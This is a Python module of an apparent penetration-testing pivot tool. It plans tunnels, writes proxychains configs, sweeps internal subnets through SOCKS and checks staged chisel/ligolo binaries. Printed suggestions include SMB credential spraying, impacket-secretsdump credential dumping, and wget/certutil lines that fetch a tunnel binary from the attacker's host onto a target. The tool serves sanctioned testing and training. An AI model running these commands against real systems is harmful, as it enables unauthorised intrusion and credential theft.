"""Subcommand implementations. Every one of these is fully non-interactive."""
from __future__ import annotations

import sys

from . import proxychains as pc
from . import socks, staging
from .constants import DC_PORTS, VERIFY_PORTS
from .display import (
    CYN, DIM, GRN, RED, WHT, YEL,
    cmd_block, fail, info, kv, ok, paired_block, section, sub, table, warn,
)
from .models import State
from .netinfo import hosts_of, list_ifaces, normalise_subnet
from .techniques import build_plan, technique_keys


# ── plan ─────────────────────────────────────────────────────────────────────

def cmd_plan(args, state: State) -> int:
    section("PIVOT PLAN")
    kv("LHOST", f"{WHT(state.lhost)}  {DIM(args._lhost_note)}")
    kv("SOCKS port", WHT(state.lport))
    kv("pivot", WHT(state.pivot or DIM('(not set — shown as PIVOT_IP)')))
    kv("internal", WHT(state.subnet or DIM('(not set — shown as INTERNAL/24)')))

    techs = build_plan(
        lhost=state.lhost,
        socks_port=state.lport,
        subnet=state.subnet,
        pivot=state.pivot,
        chisel_port=args.chisel_port,
        ligolo_port=args.ligolo_port,
        ssh_user=args.ssh_user,
        fwd_port=args.forward_port,
        only=args.only,
    )
    if not techs:
        fail(f"no technique matched --only {args.only!r}")
        info("valid keys: " + ", ".join(technique_keys()))
        return 2

    for t in techs:
        paired_block(t, show_notes=not state.exam)

    if not state.exam:
        sub("DECISION TABLE")
        table(
            [(t.key, t.label, t.when.split(".")[0][:64]) for t in techs],
            ("key", "technique", "use this when"),
        )

    sub("NEXT")
    cmd_block("after the tunnel is up", [
        f"marktunnel proxychains --port {state.lport}",
        f"marktunnel verify --port {state.lport} --sweep "
        f"{state.subnet or 'INTERNAL/24'}",
    ])
    return 0


# ── proxychains ──────────────────────────────────────────────────────────────

def cmd_proxychains(args, state: State) -> int:
    section("PROXYCHAINS CONFIG")

    chosen, existing = pc.detect_path()
    path = args.config or chosen or pc.default_target_path()

    if existing:
        ok(f"detected: {', '.join(existing)}")
    else:
        warn("no existing proxychains config found on this box "
             f"(looked in {', '.join(pc.PROXYCHAINS_PATHS)})")
    kv("target file", WHT(path))

    proxies = [(args.proxy_type, args.proxy_host, int(state.lport))]
    for extra in (args.add or []):
        parsed = _parse_proxy_arg(extra)
        if not parsed:
            fail(f"cannot parse --add {extra!r} — expected type:host:port")
            return 2
        proxies.append(parsed)

    proposed = pc.render(
        proxies,
        chain_mode="dynamic_chain" if args.dynamic else "strict_chain",
        proxy_dns=args.proxy_dns,
    )

    current = pc.read(path)

    # ── validate whichever content is relevant
    sub("VALIDATION")
    if args.check:
        if not current:
            fail(f"{path} does not exist or is unreadable — nothing to check")
            return 1
        issues = pc.validate(current, expect_port=int(state.lport))
    else:
        issues = pc.validate(proposed, expect_port=int(state.lport))
    for level, msg in issues:
        {"ok": ok, "warn": warn, "fail": fail}[level](msg)

    if args.check:
        return 0 if not any(l == "fail" for l, _ in issues) else 1

    # ── diff
    sub("DIFF")
    d = pc.diff(current, proposed, path)
    if not d:
        ok("no changes — the existing config already matches")
    else:
        for line in d:
            line = line.rstrip("\n")
            if line.startswith("+++") or line.startswith("---"):
                print(f"  {DIM(line)}")
            elif line.startswith("@@"):
                print(f"  {CYN(line)}")
            elif line.startswith("+"):
                print(f"  {GRN(line)}")
            elif line.startswith("-"):
                print(f"  {RED(line)}")
            else:
                print(f"  {line}")

    if args.dry_run:
        info("--dry-run: nothing written")
        return 0
    if not args.write:
        info("pass --write to apply this (add --force to overwrite an existing file)")
        return 0

    written, msg = pc.write(path, proposed, force=args.force)
    (ok if written else warn)(msg)
    if written:
        example = state.subnet.split("/")[0] if state.subnet else "INTERNAL_HOST"
        cmd_block("use it", [
            f"proxychains4 -f {path} nmap -sT -Pn -n -p 445,3389 {example}",
            f"marktunnel verify --port {state.lport}",
        ])
    return 0 if written else 1


def _parse_proxy_arg(value: str):
    parts = value.split(":")
    if len(parts) == 3 and parts[2].isdigit():
        return (parts[0].lower(), parts[1], int(parts[2]))
    if len(parts) == 2 and parts[1].isdigit():
        return ("socks5", parts[0], int(parts[1]))
    return None


# ── verify ───────────────────────────────────────────────────────────────────

def cmd_verify(args, state: State) -> int:
    section("TUNNEL VERIFICATION")

    phost = args.proxy_host
    try:
        pport = int(state.lport)
    except ValueError:
        fail(f"--port {state.lport!r} is not a number")
        return 2

    kv("proxy", WHT(f"socks5://{phost}:{pport}"))

    alive, msg = socks.proxy_alive(phost, pport, timeout=args.timeout)
    if not alive:
        fail(msg)
        info("start the tunnel first — see: marktunnel plan")
        return 1
    ok(msg)

    rc = 0

    # ── single target check
    if args.target_host:
        sub(f"CONNECT CHECK  {args.target_host}")
        ports = _port_list(args.ports) or [int(args.target_port or 445)]
        rows = []
        for p in ports:
            res = socks.probe(phost, pport, args.target_host, p,
                              timeout=args.timeout,
                              username=args.socks_user, password=args.socks_pass,
                              grab_banner=args.banner)
            rows.append((f"{res.host}:{res.port}", _state_str(res.state),
                         (res.banner or res.detail)[:52]))
            if res.is_open:
                state.host_found(res.host, f"port {p} reachable through the tunnel", [p])
        table(rows, ("target", "state", "detail"))
        if not any(r[1].endswith("open") or "open" in r[1] for r in rows):
            rc = 1

    # ── subnet sweep
    if args.sweep:
        cidr = normalise_subnet(args.sweep)
        if not cidr:
            fail(f"--sweep {args.sweep!r} is not a valid host or CIDR")
            return 2
        targets = hosts_of(cidr, limit=args.max_hosts)
        ports = _port_list(args.ports) or list(VERIFY_PORTS)

        sub(f"SWEEP  {cidr}")
        info(f"{len(targets)} host(s) x {len(ports)} port(s) = "
             f"{len(targets) * len(ports)} probes, {args.threads} threads, "
             f"{args.timeout}s timeout")
        if len(targets) * len(ports) > 20000:
            warn("that is a lot of probes through a single SOCKS tunnel — "
                 "consider --ports 445,3389 or a smaller CIDR")

        counter = {"done": 0, "errors": 0}
        total = len(targets) * len(ports)
        show_progress = sys.stdout.isatty() and not state.exam

        def on_result(res):
            counter["done"] += 1
            if res.state == "proxy-error":
                counter["errors"] += 1
            if show_progress and counter["done"] % 25 == 0:
                done = counter["done"]
                sys.stdout.write("\r  " + DIM(f"probed {done}/{total}") + "   ")
                sys.stdout.flush()

        found = socks.sweep(phost, pport, targets, ports,
                            timeout=args.timeout, threads=args.threads,
                            username=args.socks_user, password=args.socks_pass,
                            on_result=on_result)
        if show_progress:
            sys.stdout.write("\r" + " " * 40 + "\r")

        if counter["errors"] >= total:
            fail("every probe returned a proxy error — the tunnel is up but is not "
                 "forwarding. Check the chisel/ssh client is still running on the pivot.")
            return 1
        if counter["errors"]:
            warn(f"{counter['errors']}/{total} probes hit a proxy error "
                 "(tunnel may be saturated — lower --threads)")

        if not found:
            warn(f"no live hosts found in {cidr}. This is a real negative, not a "
                 "timeout: all probes completed.")
            info("try a wider --ports list, a longer --timeout, or the right subnet")
            rc = rc or 1
        else:
            by_host: dict[str, list[int]] = {}
            for r in found:
                by_host.setdefault(r.host, []).append(r.port)

            rows = []
            for host, plist in sorted(by_host.items(),
                                      key=lambda kv: [int(o) for o in kv[0].split(".")]):
                plist.sort()
                tag = ""
                if sum(1 for p in DC_PORTS if p in plist) >= 3:
                    tag = RED("likely DC")
                elif 445 in plist:
                    tag = YEL("SMB")
                elif 3389 in plist:
                    tag = CYN("RDP")
                rows.append((host, ",".join(str(p) for p in plist), tag))
                state.host_found(host, f"live via tunnel: ports {plist}", plist)

            print()
            ok(f"{len(by_host)} live internal host(s) through the tunnel")
            table(rows, ("host", "open ports", "note"))

            sub("NEXT")
            first = rows[0][0]
            cmd_block("attack through the tunnel", [
                f"proxychains4 nmap -sT -Pn -n -p- {first}",
                f"proxychains4 netexec smb {cidr} -u USER -p PASS",
                f"proxychains4 impacket-secretsdump DOMAIN/USER@{first}",
                f"proxychains4 xfreerdp /v:{first} /u:USER /p:PASS +clipboard",
            ])

    if not args.target_host and not args.sweep:
        info("proxy is alive. Add --target HOST or --sweep CIDR to prove it forwards.")

    if state._loot:
        try:
            state._loot.save()
            print()
            print(state._loot.summary())
        except Exception:
            pass
    return rc


def _state_str(s: str) -> str:
    return {
        "open": GRN("open"),
        "refused": YEL("refused"),
        "closed": YEL("closed"),
        "filtered": DIM("filtered"),
        "timeout": DIM("timeout"),
        "proxy-error": RED("proxy-error"),
    }.get(s, s)


def _port_list(value: str) -> list[int]:
    """Parse '445,3389,8000-8010' into a list of ints."""
    out: list[int] = []
    for chunk in (value or "").split(","):
        chunk = chunk.strip()
        if not chunk:
            continue
        if "-" in chunk:
            a, _, b = chunk.partition("-")
            if a.strip().isdigit() and b.strip().isdigit():
                lo, hi = int(a), int(b)
                if lo <= hi:
                    out.extend(range(lo, min(hi, lo + 2000) + 1))
        elif chunk.isdigit():
            out.append(int(chunk))
    seen, uniq = set(), []
    for p in out:
        if 0 < p < 65536 and p not in seen:
            seen.add(p)
            uniq.append(p)
    return uniq


# ── stage ────────────────────────────────────────────────────────────────────

def cmd_stage(args, state: State) -> int:
    section("PAYLOAD STAGING")

    results, root, cands = staging.scan(state.payload_dir)
    if root is None:
        fail("no payload directory found")
        for c in cands:
            print(f"    {DIM('tried: ' + str(c))}")
        info("create one:  mkdir -p ~/toolkit  (then drop chisel/ligolo binaries in)")
    else:
        ok(f"payload dir: {root}")

    rows = []
    for r in results:
        mark = GRN("present") if r.present else RED("MISSING")
        detail = r.path if r.present else r.url
        rows.append((r.tool, r.platform, mark, detail[:60]))
    table(rows, ("tool", "platform", "state", "path / download"))

    missing = staging.missing_critical(results)
    print()
    if missing:
        warn(f"{len(missing)} critical build(s) missing — an AD pivot will stall "
             "when you need one of these mid-exam")
        sub("FETCH THESE NOW")
        urls = sorted({m.url for m in missing})
        cmd_block("download", [f"mkdir -p {root or '~/toolkit'}"] +
                  [f"# {u}" for u in urls])
    else:
        ok("all critical pivot binaries are staged")

    if not state.exam:
        sub("HOSTING")
        cmd_block("serve them to the target", [
            f"cd {root or '~/toolkit'} && python3 -m http.server 80",
            f"# target (linux):   wget http://{state.lhost}/chisel -O /tmp/chisel",
            f"# target (windows): certutil -urlcache -split -f "
            f"http://{state.lhost}/chisel.exe C:\\Windows\\Temp\\chisel.exe",
        ])
    return 1 if missing else 0


# ── ifaces ───────────────────────────────────────────────────────────────────

def cmd_ifaces(args, state: State) -> int:
    section("LOCAL INTERFACES")
    ifaces, err = list_ifaces()
    if err:
        fail(err)
        return 1
    if not ifaces:
        warn("no usable interfaces found (all loopback/filtered)")
        return 1
    rows = [(i.name, i.ip, i.cidr, GRN("← LHOST") if i is ifaces[0] else "")
            for i in ifaces]
    table(rows, ("iface", "address", "network", ""))
    print()
    ok(f"LHOST default: {WHT(ifaces[0].ip)}  (from {ifaces[0].name})")
    return 0
